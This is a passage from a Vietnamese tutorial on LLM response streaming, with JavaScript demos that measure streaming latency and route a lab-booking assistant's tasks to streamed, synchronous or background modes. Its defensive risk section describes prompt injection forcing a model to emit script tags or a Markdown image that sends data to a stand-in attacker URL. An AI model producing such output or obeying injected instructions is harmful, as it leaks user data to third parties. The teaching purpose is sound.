  kichBan: { treDauMs: 70, treMs: 18, traLoi: () =&gt; ANSWER },
});
const srvHeavyPrefill = await batLlmGia({
  port: 18923,
  kichBan: { treDauMs: 420, treMs: 18, traLoi: () =&gt; ANSWER }, // lịch sử quá dài hoặc model suy luận dừng trước khi nhả chữ
});
const srvFakeBuffered = await batLlmGia({
  port: 18924,
  kichBan: { treDauMs: 520, treMs: 0, traLoi: () =&gt; ANSWER }, // cổng/proxy gom đệm rồi xả toàn bộ một lúc
});

function percentile(sorted, p) {
  if (sorted.length === 0) return 0;
  const idx = Math.min(sorted.length - 1, Math.ceil((p / 100) * sorted.length) - 1);
  return sorted[idx];
}

function summarizeMetrics(label, sdkName, t0, arrivalTimes, chars) {
  const totalMs = performance.now() - t0;
  const ttftMs = arrivalTimes.length ? arrivalTimes[0] - t0 : totalMs;
  const gaps = [];
  for (let i = 1; i &lt; arrivalTimes.length; i++) {
    gaps.push(arrivalTimes[i] - arrivalTimes[i - 1]);
  }
  const sortedGaps = [...gaps].sort((a, b) =&gt; a - b);
  const avgItl = gaps.length ? gaps.reduce((s, x) =&gt; s + x, 0) / gaps.length : 0;
  const p95Itl = percentile(sortedGaps, 95);
  const maxItl = sortedGaps.length ? sortedGaps.at(-1) : 0;
  const spreadMs = arrivalTimes.length &gt; 1 ? arrivalTimes.at(-1) - arrivalTimes[0] : 0;
  const spreadPct = totalMs &gt; 0 ? Math.round((spreadMs / totalMs) * 100) : 0;
  const chunksPerSec =
    spreadMs &gt; 0
      ? (arrivalTimes.length - 1) / (spreadMs / 1000)
      : totalMs &gt; 0
        ? arrivalTimes.length / (totalMs / 1000)
        : 0;

  let verdict = 'SMOOTH_UX';
  if (arrivalTimes.length &gt;= 10 &amp;&amp; (spreadPct &lt; 15 || avgItl &lt; 3)) {
    verdict = 'FAKE_OR_BUFFERED_STREAM';
  } else if (ttftMs &gt; 300) {
    verdict = 'HIGH_TTFT_PREFILL_OR_THINKING';
  }

  return {
    label,
    sdkName,
    ttftMs: Math.round(ttftMs),
    avgItl: Number(avgItl.toFixed(1)),
    p95Itl: Number(p95Itl.toFixed(1)),
    maxItl: Number(maxItl.toFixed(1)),
    chunksPerSec: Number(chunksPerSec.toFixed(1)),
    totalMs: Math.round(totalMs),
    spreadPct,
    chunks: arrivalTimes.length,
    chars,
    verdict,
  };
}

async function measureOpenAI(label, baseURL) {
  const oa = new OpenAI({ baseURL, apiKey: 'sk-demo', maxRetries: 0 });
  const t0 = performance.now();
  const times = [];
  let chars = 0;

  const stream = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: 'Hướng dẫn quy trình đặt phòng LabFlow?' }],
  });
  for await (const chunk of stream) {
    const delta = chunk.choices[0]?.delta?.content ?? '';
    if (delta) {
      times.push(performance.now());
      chars += delta.length;
    }
  }
  return summarizeMetrics(label, 'OpenAI', t0, times, chars);
}

async function measureAnthropic(label, baseURL) {
  const an = new Anthropic({ baseURL, apiKey: 'sk-demo', maxRetries: 0 });
  const t0 = performance.now();
  const times = [];
  let chars = 0;

  const stream = an.messages.stream({
    model: 'MODEL_TOT',
    max_tokens: 200,
    messages: [{ role: 'user', content: 'Hướng dẫn quy trình đặt phòng LabFlow?' }],
  });
  stream.on('text', (delta) =&gt; {
    if (delta) {
      times.push(performance.now());
      chars += delta.length;
    }
  });
  await stream.finalMessage();
  return summarizeMetrics(label, 'Anthropic', t0, times, chars);
}

try {
  const rows = [
    await measureOpenAI('A. Short prompt (OpenAI)', srvSmooth.baseURLOpenAI),
    await measureAnthropic('A. Short prompt (Anthropic)', srvSmooth.baseURLAnthropic),
    await measureOpenAI('B. Heavy prefill / thinking', srvHeavyPrefill.baseURLOpenAI),
    await measureAnthropic('C. Fake buffered gateway', srvFakeBuffered.baseURLAnthropic),
  ];

  console.log('=== BANG DO 4 CHI SO TRAI NGHIEM STREAMING (MOT LAN CHAY TREN MAY SOAN) ===');
  for (const r of rows) {
    console.log(
      &#96;&#36;{r.label.padEnd(28)} | TTFT:&#36;{String(r.ttftMs).padStart(4)}ms | ITL avg/p95:&#36;{String(r.avgItl).padStart(4)}/&#36;{String(r.p95Itl).padStart(4)}ms | Rate:&#36;{String(r.chunksPerSec).padStart(5)} ch/s | Total:&#36;{String(r.totalMs).padStart(4)}ms | Spread:&#36;{String(r.spreadPct).padStart(2)}% | &#36;{r.verdict}&#96;
    );
  }
  console.log(
    &#96;&#92;nGhi chu: Profile C co Total (&#36;{rows[3].totalMs}ms) NGAN HON Profile A (&#36;{rows[0].totalMs}ms) va B (&#36;{rows[2].totalMs}ms), nhung Spread chi &#36;{rows[3].spreadPct}% va ITL trung binh &#36;{rows[3].avgItl}ms -&gt; nguoi dung van nhin man hinh trang den tan luc don cuc.&#96;
  );
} finally {
  await Promise.all([srvSmooth.dong(), srvHeavyPrefill.dong(), srvFakeBuffered.dong()]);
}</code></pre>
<div class="out">=== BANG DO 4 CHI SO TRAI NGHIEM STREAMING (MOT LAN CHAY TREN MAY SOAN) ===
A. Short prompt (OpenAI)     | TTFT:  87ms | ITL avg/p95:20.1/21.8ms | Rate: 49.8 ch/s | Total: 996ms | Spread:89% | SMOOTH_UX
A. Short prompt (Anthropic)  | TTFT:  84ms | ITL avg/p95:19.4/20.4ms | Rate: 51.5 ch/s | Total: 959ms | Spread:89% | SMOOTH_UX
B. Heavy prefill / thinking  | TTFT: 425ms | ITL avg/p95:19.7/23.6ms | Rate: 50.7 ch/s | Total:1312ms | Spread:66% | HIGH_TTFT_PREFILL_OR_THINKING
C. Fake buffered gateway     | TTFT: 532ms | ITL avg/p95: 1.7/ 5.5ms | Rate:575.3 ch/s | Total: 609ms | Spread:13% | FAKE_OR_BUFFERED_STREAM

Ghi chu: Profile C co Total (609ms) NGAN HON Profile A (996ms) va B (1312ms), nhung Spread chi 13% va ITL trung binh 1.7ms -&gt; nguoi dung van nhin man hinh trang den tan luc don cuc.</div>

<p>Hãy soi kỹ dòng B và dòng C — đây chính là điểm kỹ sư có kinh nghiệm nhìn ra ngay trên bảng số đo:</p>
<ul>
  <li><strong>Hồ sơ A (OpenAI &amp; Anthropic):</strong> TTFT chỉ <code>84–87 ms</code>, ITL đều tăm tắp (<code>19,4–21,8 ms</code>, <code>p95</code> sát trung bình, tốc độ chảy <code>49,8–51,5 ch/s</code>), chữ trải dài mượt trên <code>89%</code> tổng thời gian. Cả hai SDK đều cho trải nghiệm mượt như nhau khi không bị giữ đệm.</li>
  <li><strong>Hồ sơ B (Prefill nặng / dừng suy luận):</strong> Pha nhả chữ phía sau vẫn rất mượt (<code>ITL p95: 23,6 ms</code>, <code>Rate: 50,7 ch/s</code>, <code>Spread: 66%</code>), nhưng TTFT nhảy vọt gần gấp 5 lên <code>425 ms</code>. Cách xử lý: cắt bớt lịch sử hội thoại dư thừa (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-1-cau-truc-message">Bài 1.1</a>), dùng prompt caching (lưu đệm phần prompt lặp lại) nếu nhà cung cấp hỗ trợ, và hiện trạng thái rõ ràng trên giao diện (<em>"Đang kiểm tra quy định phòng lab..."</em>) trong lúc chờ chữ đầu.</li>
  <li><strong>Hồ sơ C (Cổng giữ đệm / stream giả):</strong> Tổng thời gian lại <em>ngắn nhất bảng</em> (<code>609 ms</code>!), nhưng TTFT kéo tới <code>532 ms</code>, độ trải <code>Spread</code> tụt còn <code>13%</code>, còn tốc độ vọt lên mức phi tự nhiên <code>575,3 ch/s</code> (khoảng cách giữa 2 mẩu chữ chỉ <code>1,7 ms</code>). Dấu vân tay số liệu này bóc trần ngay lập tức việc có tầng cổng hoặc nginx đang gom đệm rồi xả một lần.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Đánh giá trải nghiệm chỉ bằng Total Latency hoặc tin vào header HTTP mà không đo độ trải chữ (<code>Spread</code>).</strong> Một route trả đúng <code>Content-Type: text/event-stream</code> vẫn có thể khiến người dùng nhìn màn hình trắng tinh nếu nginx gom các mẩu nhỏ vào buffer, Express bật nén gzip mà không đẩy ra (flush), hoặc cổng LLM phía trên dồn hết chunk rồi xả trong 1 ms. Luôn đo TTFT, ITL p95 và <code>Spread (%)</code> từ một client bên ngoài <code>localhost</code>.</p></div>

<h3>3. Khi nào KHÔNG cần streaming — và khi nào streaming còn làm hại hệ thống</h3>
<p>Sau khi thấy streaming cải thiện ô chat rõ rệt, rất nhiều bạn mới học nhảy sang thái cực ngược lại: bật <code>stream: true</code> cho <em>mọi lời gọi LLM trong toàn bộ dự án</em>. Làm vậy chỉ rước thêm code rắc rối, khó xử lý lỗi, mà đôi khi còn gây lỗi thật.</p>
<p>Hãy liên tưởng sự khác nhau giữa <strong>hướng dẫn viên du lịch</strong> và <strong>hoá đơn thuế</strong>. Du khách rất thích nghe hướng dẫn viên nói từng câu một (streaming). Nhưng máy quét kế toán không thể hạch toán nửa tờ hoá đơn — nó cần nguyên tờ hoá đơn trọn vẹn, đã kiểm tra đủ trường rồi mới ghi vào sổ (non-streaming).</p>
<p>Hãy chủ động <strong>KHÔNG streaming</strong> (hoặc không stream thẳng ra màn hình người dùng) trong 5 tình huống sau:</p>
<ol>
  <li><strong>Việc chạy nền và chạy theo lịch (background / scheduled jobs):</strong> Tóm tắt log cảm biến IoT phòng lab lúc 02:00 sáng, gắn nhãn hàng loạt 500 phiếu góp ý sinh viên, hay bản tin tự sinh mỗi sáng trên cuongthai.com (lưu ý chuyện thật của cuongthai.com: việc AI chạy nền <strong>mặc định TẮT</strong> để tránh quên một biến môi trường là mỗi sáng tự sinh bài và tự tính tiền!). Chẳng có ai ngồi nhìn màn hình xem từng chữ chạy lúc nửa đêm cả — hãy gọi non-streaming trong một worker chạy nền và trả HTTP <code>202 Accepted</code> kèm <code>jobId</code> (bạn sẽ học sâu hàng đợi và worker ở khoá <a href="/courses/background-jobs">Queues &amp; Background Jobs</a>).</li>
  <li><strong>Luồng trích xuất JSON có cấu trúc cho máy đọc (machine-read structured output):</strong> Trích <code>{"roomCode":"B201","date":"2026-12-05","seats":25}</code> để đưa vào Zod/Pydantic rồi lưu PostgreSQL (<a href="/courses/llm-apps/learn?lessonSlug=llm-4-2-json-schema">Bài 4.2</a>). Nửa chuỗi JSON cụt (<code>{"roomCode":"B2</code>) không thể qua <code>JSON.parse()</code> hay kiểm tra schema. Bật streaming ở đây chỉ làm code phức tạp thêm mà câu lệnh <code>INSERT</code> vẫn phải đợi tới ký tự cuối cùng.</li>
  <li><strong>Lời gọi phân loại / định tuyến siêu ngắn (short classification):</strong> Trả về 1 nhãn dài 5–10 token như <code>BOOKING</code>, <code>POLICY</code>, <code>SPAM</code> bằng <code>MODEL_RE</code> vốn đã xong gần như ngay lập tức. Gọi HTTP JSON bình thường dễ retry, dễ log và dễ viết test hơn nhiều.</li>
  <li><strong>Bắt buộc kiểm duyệt an toàn / pháp lý trọn câu trước khi hiện (pre-display compliance check):</strong> Nếu ứng dụng bắt buộc phải quét <em>toàn bộ</em> câu trả lời để chặn rò rỉ dữ liệu cá nhân (PII), HTML độc hại, hoặc phát ngôn sai chính sách trước khi một chữ nào lọt ra màn hình khách hàng, việc stream từng từ sẽ cực kỳ nguy hiểm: một câu hứa sai đã hiện lên mắt khách thì thu hồi không kịp. Nhớ vụ án thật <strong>Moffatt v. Air Canada</strong> (Tòa giải quyết tranh chấp dân sự British Columbia, tháng 2/2024): hãng hàng không phải chịu trách nhiệm pháp lý về thông tin sai do chatbot hỗ trợ của hãng trả lời khách. Ở lĩnh vực rủi ro cao, hãy xác minh dữ liệu/chính sách trước khi hiển thị.</li>
  <li><strong>Lưu đệm nguyên câu trả lời (response caching trên Redis):</strong> Lưu trọn một câu trả lời JSON vào Redis cho những câu hỏi lặp đi lặp lại (<em>"Phòng lab B201 mấy giờ đóng cửa?"</em>) cực kỳ gọn nhẹ khi không stream. Nếu đang stream mà muốn cache, bạn phải gom thêm bản sao song song và chặn chặt ca bị huỷ giữa chừng kẻo lưu nhầm câu trả lời cụt đầu cụt đuôi vào Redis.</li>
</ol>

<table>
  <thead>
    <tr>
      <th>Tính năng trong LabFlow / Sản phẩm</th>
      <th>Ai đọc kết quả?</th>
      <th>Độ dài output thường gặp</th>
      <th>Cần kiểm trọn gói trước khi hiện?</th>
      <th>Chế độ nên chọn</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Chat hỏi đáp sinh viên (<code>interactive_chat</code>)</td>
      <td>Người dùng đọc từng chữ</td>
      <td>Trung bình–Dài (100–500 token)</td>
      <td>Lọc XSS từng phần trên UI</td>
      <td><strong>Stream (SSE)</strong></td>
    </tr>
    <tr>
      <td>Phân loại ý định (<code>classify_intent</code>)</td>
      <td>Code backend</td>
      <td>Rất ngắn (5–20 token JSON)</td>
      <td>Validate bằng Zod</td>
      <td><strong>Đồng bộ Non-stream</strong></td>
    </tr>
    <tr>
      <td>Trích đơn đặt phòng (<code>extract_booking</code>)</td>
      <td>Backend + PostgreSQL</td>
      <td>Ngắn (30–80 token JSON)</td>
      <td><code>JSON.parse</code> + Zod + kiểm CSDL</td>
      <td><strong>Đồng bộ Non-stream</strong></td>
    </tr>
    <tr>
      <td>Tóm tắt cảm biến IoT đêm (<code>nightly_iot_digest</code>)</td>
      <td>Báo cáo lưu sẵn / email sáng</td>
      <td>Dài (400–1.500 token)</td>
      <td>Có, trước khi lưu/gửi</td>
      <td><strong>Việc chạy nền (Non-stream)</strong></td>
    </tr>
    <tr>
      <td>Tổng hợp nhiều tài liệu chạy lâu (&gt; 30 giây)</td>
      <td>Người dùng xem sau</td>
      <td>Rất dài / nhiều bước</td>
      <td>Có (tránh lỗi Cloudflare 524)</td>
      <td><strong>Việc chạy nền + Poll / Thông báo</strong></td>
    </tr>
  </tbody>
</table>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Làn 1 — Người đang ngồi đọc trực tiếp → SSE Stream</div><div class="lz-nsub">Có người thật chờ đoạn văn dài hơn ~1–2 giây. Bật <code>stream: true</code>, chuyển tiếp ngay không gom đệm và gắn nút Dừng sớm.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Làn 2 — Máy đọc JSON nhanh → HTTP Đồng bộ Non-Stream</div><div class="lz-nsub">Code cần trọn một object JSON hợp lệ (phân loại, trích xuất, định tuyến) xong trong vài giây. Dùng <code>stream: false</code> + JSON schema chặt + Zod/Pydantic.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Làn 3 — Chạy lô nặng hoặc theo lịch → Việc chạy nền (Background Job)</div><div class="lz-nsub">Không có người ngồi xem trực tiếp, hoặc chạy lâu có nguy cơ đụng ngưỡng cắt của Cloudflare (~100–125s HTTP 524). Trả <code>202 Accepted</code>, chạy worker non-streaming, và giữ cờ chạy nền <strong>mặc định TẮT</strong>.</div></div></div>
</div>

<h4>Demo 3 — Bộ định tuyến 3 làn bằng Express 5 cho Trợ lý LabFlow</h4>
<p>Thay vì mỗi route tự đoán xem có nên stream hay không, các đội làm sản phẩm đặt một <strong>bảng chính sách giao nhận (delivery policy table)</strong> ngay cạnh bảng phân việc cho model. Chạy <code>chay/llm-3-1-vi-sao-streaming/03-bo-dinh-tuyen-stream-hay-khong.mjs</code> để nhìn cả 3 làn chạy thật cạnh nhau trên Express 5:</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/03-bo-dinh-tuyen-stream-hay-khong.mjs
// Demo 3: Bộ định tuyến 3 làn trên Express 5 cho Trợ lý LabFlow:
//   Làn 1 (interactive_chat)   -&gt; Stream SSE (người dùng đọc trực tiếp)
//   Làn 2 (classify_intent)    -&gt; Đồng bộ non-stream + kiểm JSON bằng Zod (máy đọc)
//   Làn 3 (nightly_iot_digest) -&gt; Hàng đợi chạy nền, mặc định TẮT qua biến môi trường
import express from 'express';
import OpenAI from 'openai';
import { z } from 'zod';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const llmSrv = await batLlmGia({
  port: 18925,
  kichBan: {
    treDauMs: 40,
    treMs: 12,
    traLoi: (msgs) =&gt; {
      const last = msgs.at(-1)?.content ?? '';
      if (last.includes('IoT')) {
        return 'Báo cáo đêm: cảm biến DHT22 phòng B201 ổn định ở 25.4C, độ ẩm 58%, không phát hiện quá nhiệt.';
      }
      return 'Chào bạn! Phòng B201 trống khung 14:00-16:00 chiều nay, bạn có thể tạo yêu cầu đặt phòng ngay trên LabFlow.';
    },
    json: (schema) =&gt; {
      if (schema?.properties?.roomCode) {
        return { roomCode: 'B201', date: '2026-12-05', seats: 25 };
      }
      return { intent: 'BOOKING', confidence: 0.96, needsHumanApproval: false };
    },
  },
});

const oa = new OpenAI({ baseURL: llmSrv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });

// Bảng chính sách tường minh: việc -&gt; chế độ giao nhận &amp; nhóm model
const DELIVERY_POLICY = {
  interactive_chat: { mode: 'stream_sse', model: 'MODEL_TOT', reason: 'Human reads word-by-word' },
  classify_intent: { mode: 'sync_json', model: 'MODEL_RE', reason: 'Machine parses JSON; &lt; 20 tokens' },
  nightly_iot_digest: { mode: 'background_job', model: 'MODEL_RE', reason: 'No live user watching; batch job' },
};

const IntentSchema = z.object({
  intent: z.enum(['BOOKING', 'POLICY', 'EQUIPMENT', 'SPAM']),
  confidence: z.number().min(0).max(1),
  needsHumanApproval: z.boolean(),
});

// Việc AI chạy nền MẶC ĐỊNH TẮT (quy tắc an toàn của cuongthai.com: tránh quên cờ mà tự đốt tiền mỗi sáng)
let enableBgAiJobs = false;
const jobStore = new Map();
let jobSeq = 0;

const app = express();
app.use(express.json({ limit: '16kb' }));

// LÀN 1: Hỏi đáp tương tác -&gt; Stream SSE ngay lập tức
app.post('/api/labflow/chat-ask', async (req, res) =&gt; {
  const policy = DELIVERY_POLICY.interactive_chat;
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const stream = await oa.chat.completions.create({
    model: policy.model,
    stream: true,
    messages: [{ role: 'user', content: String(req.body.question ?? '') }],
  });
  for await (const chunk of stream) {
    const text = chunk.choices[0]?.delta?.content ?? '';
    if (text) res.write(&#96;data: &#36;{JSON.stringify({ text })}&#92;n&#92;n&#96;);
  }
  res.write('data: [DONE]&#92;n&#92;n');
  res.end();
});

// LÀN 2: Phân loại ngắn cho máy đọc -&gt; Không stream + kiểm Zod
app.post('/api/labflow/classify', async (req, res) =&gt; {
  const policy = DELIVERY_POLICY.classify_intent;
  const r = await oa.chat.completions.create({
    model: policy.model,
    stream: false,
    messages: [{ role: 'user', content: String(req.body.text ?? '') }],
    response_format: {
      type: 'json_schema',
      json_schema: {
        name: 'intent_result',
        strict: true,
        schema: {
          type: 'object',
          properties: {
            intent: { type: 'string', enum: ['BOOKING', 'POLICY', 'EQUIPMENT', 'SPAM'] },
            confidence: { type: 'number' },
            needsHumanApproval: { type: 'boolean' },
          },
          required: ['intent', 'confidence', 'needsHumanApproval'],
          additionalProperties: false,
        },
      },
    },
  });
  let rawJson;
  try {
    rawJson = JSON.parse(r.choices[0].message.content ?? '');
  } catch {
    return res.status(502).json({ error: 'INVALID_MODEL_JSON' });
  }
  const checked = IntentSchema.safeParse(rawJson);
  if (!checked.success) return res.status(502).json({ error: 'INVALID_MODEL_JSON' });
  return res.status(200).json({ mode: policy.mode, result: checked.data, usage: r.usage });
});

// LÀN 3: Báo cáo chạy nền -&gt; Hàng đợi bất đồng bộ (202 Accepted), mặc định TẮT
app.post('/api/labflow/nightly-digest', (req, res) =&gt; {
  const policy = DELIVERY_POLICY.nightly_iot_digest;
  if (!enableBgAiJobs) {
    return res.status(503).json({
      error: 'BACKGROUND_AI_DISABLED',
      hint: 'Set ENABLE_BG_AI_JOBS=true explicitly to avoid accidental scheduled token bills.',
    });
  }
  const jobId = &#96;job_&#36;{++jobSeq}&#96;;
  jobStore.set(jobId, { id: jobId, status: 'queued', mode: policy.mode, summary: null });

  // Mô phỏng worker chạy nền xử lý bất đồng bộ (không stream)
  setImmediate(async () =&gt; {
    const r = await oa.chat.completions.create({
      model: policy.model,
      stream: false,
      messages: [{ role: 'user', content: 'Tóm tắt log cảm biến IoT phòng B201 đêm qua.' }],
    });
    jobStore.set(jobId, {
      id: jobId,
      status: 'completed',
      mode: policy.mode,
      summary: r.choices[0].message.content,
      usage: r.usage,
    });
  });

  return res.status(202).json({ jobId, status: 'queued', mode: policy.mode });
});

app.get('/api/labflow/jobs/:id', (req, res) =&gt; {
  const job = jobStore.get(req.params.id);
  if (!job) return res.status(404).json({ error: 'JOB_NOT_FOUND' });
  return res.status(200).json(job);
});

const apiSrv = await new Promise((resolve) =&gt; {
  const s = app.listen(18926, '127.0.0.1', () =&gt; resolve(s));
});

try {
  // Thử Làn 1: Streaming SSE
  const t0 = performance.now();
  const r1 = await fetch('http://127.0.0.1:18926/api/labflow/chat-ask', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ question: 'Chiều nay B201 trống không?' }),
  });
  let ttftMs = null;
  let sseChunks = 0;
  let assembled = '';
  const reader = r1.body.getReader();
  const dec = new TextDecoder();
  let buf = '';
  for (;;) {
    const { done, value } = await reader.read();
    buf += done ? dec.decode() : dec.decode(value, { stream: true });
    const parts = buf.split('&#92;n&#92;n');
    buf = done ? '' : (parts.pop() ?? '');
    for (const part of parts) {
      if (part.startsWith('data: ') &amp;&amp; !part.includes('[DONE]')) {
        const obj = JSON.parse(part.slice(6));
        if (ttftMs === null) ttftMs = Math.round(performance.now() - t0);
        sseChunks++;
        assembled += obj.text;
      }
    }
    if (done) break;
  }
  console.log('=== LANE 1: INTERACTIVE CHAT (STREAM SSE) ===');
  console.log(&#96;HTTP &#36;{r1.status} | Content-Type=&#36;{r1.headers.get('content-type')} | TTFT=&#36;{ttftMs}ms | Chunks=&#36;{sseChunks}&#96;);
  console.log(&#96;Preview: "&#36;{assembled.slice(0, 68)}..."&#96;);

  // Thử Làn 2: Phân loại JSON không stream
  const r2 = await fetch('http://127.0.0.1:18926/api/labflow/classify', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ text: 'Đặt phòng B201 chiều thứ Tư 14h' }),
  });
  const d2 = await r2.json();
  console.log('&#92;n=== LANE 2: CLASSIFY INTENT (SYNC NON-STREAM JSON) ===');
  console.log(&#96;HTTP &#36;{r2.status} | mode=&#36;{d2.mode} | result=&#36;{JSON.stringify(d2.result)}&#96;);

  // Thử Làn 3A: Việc chạy nền khi đang mặc định TẮT
  const r3a = await fetch('http://127.0.0.1:18926/api/labflow/nightly-digest', { method: 'POST' });
  console.log('&#92;n=== LANE 3A: NIGHTLY DIGEST (MAC DINH TAT) ===');
  console.log(&#96;HTTP &#36;{r3a.status} | body=&#36;{JSON.stringify(await r3a.json())}&#96;);

  // Thử Làn 3B: Việc chạy nền sau khi bật cờ tường minh
  enableBgAiJobs = true;
  const r3b = await fetch('http://127.0.0.1:18926/api/labflow/nightly-digest', { method: 'POST' });
  const queued = await r3b.json();
  await new Promise((r) =&gt; setTimeout(r, 60));
  const r3Poll = await fetch(&#96;http://127.0.0.1:18926/api/labflow/jobs/&#36;{queued.jobId}&#96;);
  const finished = await r3Poll.json();
  console.log('&#92;n=== LANE 3B: NIGHTLY DIGEST (BAT CO TUONG MINH -&gt; 202 + WORKER) ===');
  console.log(&#96;Submit: HTTP &#36;{r3b.status} | &#36;{JSON.stringify(queued)}&#96;);
  console.log(&#96;Poll:   HTTP &#36;{r3Poll.status} | status=&#36;{finished.status} | summary="&#36;{finished.summary}"&#96;);
  console.log(&#96;&#92;nLLM log: &#36;{JSON.stringify(llmSrv.nhatKy.map((x) =&gt; ({ model: x.model, stream: x.stream })))}&#96;);
} finally {
  await new Promise((r) =&gt; apiSrv.close(r));
  await llmSrv.dong();
}</code></pre>
<div class="out">=== LANE 1: INTERACTIVE CHAT (STREAM SSE) ===
HTTP 200 | Content-Type=text/event-stream; charset=utf-8 | TTFT=66ms | Chunks=20
Preview: "Chào bạn! Phòng B201 trống khung 14:00-16:00 chiều nay, bạn có thể t..."

=== LANE 2: CLASSIFY INTENT (SYNC NON-STREAM JSON) ===
HTTP 200 | mode=sync_json | result={"intent":"BOOKING","confidence":0.96,"needsHumanApproval":false}

=== LANE 3A: NIGHTLY DIGEST (MAC DINH TAT) ===
HTTP 503 | body={"error":"BACKGROUND_AI_DISABLED","hint":"Set ENABLE_BG_AI_JOBS=true explicitly to avoid accidental scheduled token bills."}

=== LANE 3B: NIGHTLY DIGEST (BAT CO TUONG MINH -&gt; 202 + WORKER) ===
Submit: HTTP 202 | {"jobId":"job_1","status":"queued","mode":"background_job"}
Poll:   HTTP 200 | status=completed | summary="Báo cáo đêm: cảm biến DHT22 phòng B201 ổn định ở 25.4C, độ ẩm 58%, không phát hiện quá nhiệt."

LLM log: [{"model":"MODEL_TOT","stream":true},{"model":"MODEL_RE","stream":false},{"model":"MODEL_RE","stream":false}]</div>

<p>Nhìn dòng <code>LLM log</code> cuối cùng: cùng một backend Express đã tách mạch lạc <code>interactive_chat</code> sang <code>MODEL_TOT</code> có <code>stream: true</code>, <code>classify_intent</code> sang <code>MODEL_RE</code> với <code>stream: false</code> + kiểm Zod, còn <code>nightly_iot_digest</code> đi vào worker bất đồng bộ không stream và bị khoá mặc định khi chưa bật cờ. (Ghi chú: Demo 3 cố tình giữ Làn 1 tối giản để tập trung vào quyết định chọn làn — phần xử lý lỗi giữa stream, nhịp ping giữ kết nối và dọn dẹp khi client ngắt sẽ được xây đầy đủ ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a> và <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>.)</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Nhét một tác vụ tóm tắt chạy 90 giây vào endpoint HTTP đồng bộ, HOẶC cố stream từng mẩu JSON cụt cho code tự parse.</strong> Giữ một việc chạy lô nặng trong request tương tác dễ dính lỗi cắt ngang Cloudflare <code>524</code> và chiếm cứng socket của server; còn bật stream cho JSON có cấu trúc chỉ làm code phức tạp thêm mà không mang lại lợi ích trải nghiệm nào. Luôn chọn làn trước khi viết code: <em>Ai đọc kết quả, và việc đó chạy mất bao lâu?</em></p></div>

<h3>4. Góc kẻ xấu &amp; rủi ro vận hành riêng của streaming — và cách phòng thủ</h3>
<p>Một REST endpoint bình thường xử lý xong trong 20 mili-giây rồi trả lại socket HTTP ngay. Còn một endpoint streaming LLM giữ mở nguyên một dây kết nối xuyên suốt từ Cloudflare → nginx → tiến trình Express/FastAPI → nhà cung cấp LLM kéo dài 5 đến 30 giây — và mỗi mili-giây mở kết nối ấy đều đang đếm tiền theo token. Điều đó mở ra 4 bề mặt tấn công và rủi ro riêng của streaming:</p>
<ol>
  <li><strong>Cạn kiệt kết nối đồng thời (concurrent stream exhaustion — chiếm hết socket):</strong> Kẻ xấu (hoặc một vòng lặp lỗi ở frontend) mở cùng lúc hàng chục luồng streaming vào một VPS nhỏ (như VPS 6 GB RAM của cuongthai.com). Nếu không có giới hạn số stream đồng thời theo từng người dùng và toàn server, chỉ một người cũng có thể chiếm sạch chỗ của cả lớp và làm cạn hạn mức gọi API của nhà cung cấp khiến sinh viên thật nhận lỗi <code>429</code> hoặc timeout.</li>
  <li><strong>Đốt tiền "ma" khi ngắt kết nối không huỷ upstream (ghost billing):</strong> Kẻ xấu gửi câu hỏi đòi output thật dài (<em>"Viết bài luận 2.000 từ..."</em>) rồi đóng kết nối TCP ngay sau 100 ms, lặp lại 50 lần mỗi phút. Nếu backend không truyền <code>AbortController</code> để ngắt lời gọi lên nhà cung cấp LLM ngay khi khách rời đi, nhà cung cấp vẫn tiếp tục sinh đủ 2.000 token và tính tiền trọn gói cho một cái tab đã đóng!</li>
  <li><strong>Chèn mã độc / rò dữ liệu ngay giữa lúc stream (mid-stream XSS &amp; Prompt Injection — OWASP LLM01 &amp; LLM05):</strong> Nếu kẻ xấu cài prompt injection ép model stream ra HTML trần (<code>&lt;script&gt;...</code>) hoặc ảnh Markdown mang dữ liệu (<code>![x](https://attacker.invalid/?data=...)</code>), một frontend render HTML thô ngay khi từng chunk tới sẽ kích hoạt mã độc <em>giữa chừng</em> trước cả khi câu trả lời kết thúc. Tuyệt đối không bơm thẳng HTML của LLM vào DOM; hãy lọc Markdown và chặn tải ảnh ngoài tuỳ tiện (học kỹ ở <a href="/courses/llm-apps/learn?lessonSlug=llm-7-1-prompt-injection">Bài 7.1</a> và <a href="/courses/llm-apps/learn?lessonSlug=llm-7-3-loc-output">Bài 7.3</a>).</li>
  <li><strong>Tiêu thụ token không giới hạn (Unbounded Consumption — OWASP LLM10):</strong> Hiệu ứng chữ chạy êm ái che giấu hoá đơn đang phình to phía sau. Luôn đặt trần <code>max_completion_tokens</code> / <code>max_tokens</code> tường minh — và nhớ bài học thật của cuongthai.com: phải kiểm thử xem model mình chọn có thật sự tôn trọng <code>max_tokens</code> hay không, vì từng có model phớt lờ tham số này và trả dài gấp hàng chục lần, làm vô hiệu mọi trần chi phí!</li>
</ol>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Rìa &amp; Xác thực</span><span class="lz-v">Bắt buộc đăng nhập + giới hạn câu/phút, câu/ngày theo người dùng và theo IP (đếm theo <em>câu hỏi</em> như cuongthai.com) trước khi chạm tới LLM.</span></div>
